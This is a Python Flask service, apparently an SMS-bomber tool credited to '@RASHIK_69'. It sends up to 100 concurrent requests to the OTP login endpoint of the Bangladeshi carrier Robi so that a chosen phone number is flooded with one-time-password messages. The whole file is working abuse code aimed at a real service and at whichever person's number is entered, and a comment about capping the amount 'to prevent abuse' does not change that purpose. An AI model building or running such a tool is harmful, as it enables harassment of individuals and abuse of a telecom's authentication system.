import asyncio
import aiohttp
from flask import Flask, request, jsonify

app = Flask(__name__)

# ✅ Owner updated
OWNER = "@RASHIK_69"

async def send_otp(session, phone):
    if phone.startswith("0"):
        phone = phone[1:]

    url = "https://smart1216.robi.com.bd/robi_sivr/public/login/phone"
    payload = {"cli": phone}
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Linux; Android 11)",
        "Origin": "https://smart1216.robi.com.bd",
        "Referer": "https://smart1216.robi.com.bd/robi_sivr/public/login"
    }

    try:
        async with session.post(url, json=payload, headers=headers, timeout=aiohttp.ClientTimeout(total=10)) as response:
            data = await response.json()
            return data.get("errorCode") == 1000
    except:
        return False

@app.route('/robi', methods=['GET'])
def robi_api():
    target = request.args.get('num', '').strip()
    try:
        amount = request.args.get('amount', default=1, type=int)
    except ValueError:
        amount = 1

    # ✅ Better validation: digits only and length
    if not target.isdigit() or len(target) != 11:
        return jsonify({"status": "failed", "msg": "Invalid number"}), 400

    if amount <= 0:
        return jsonify({"status": "failed", "msg": "Amount must be positive"}), 400

    # Cap the amount to prevent abuse
    amount = min(amount, 100)

    # ✅ `asyncio.run()` is safe here because Flask runs without a pre‑existing event loop
    return asyncio.run(handle_requests(target, amount))

async def handle_requests(target, amount):
    async with aiohttp.ClientSession() as session:
        tasks = [send_otp(session, target) for _ in range(amount)]
        results = await asyncio.gather(*tasks)
        success_count = sum(results)

    return jsonify({
        "status": "success" if success_count > 0 else "failed",
        "target": target,
        "sent_amount": success_count,
        "requested": amount,
        "owner": OWNER
    })

if __name__ == '__main__':
    # For development only – use a production WSGI server (gunicorn) in real deployments
    app.run(host='0.0.0.0', port=8080)
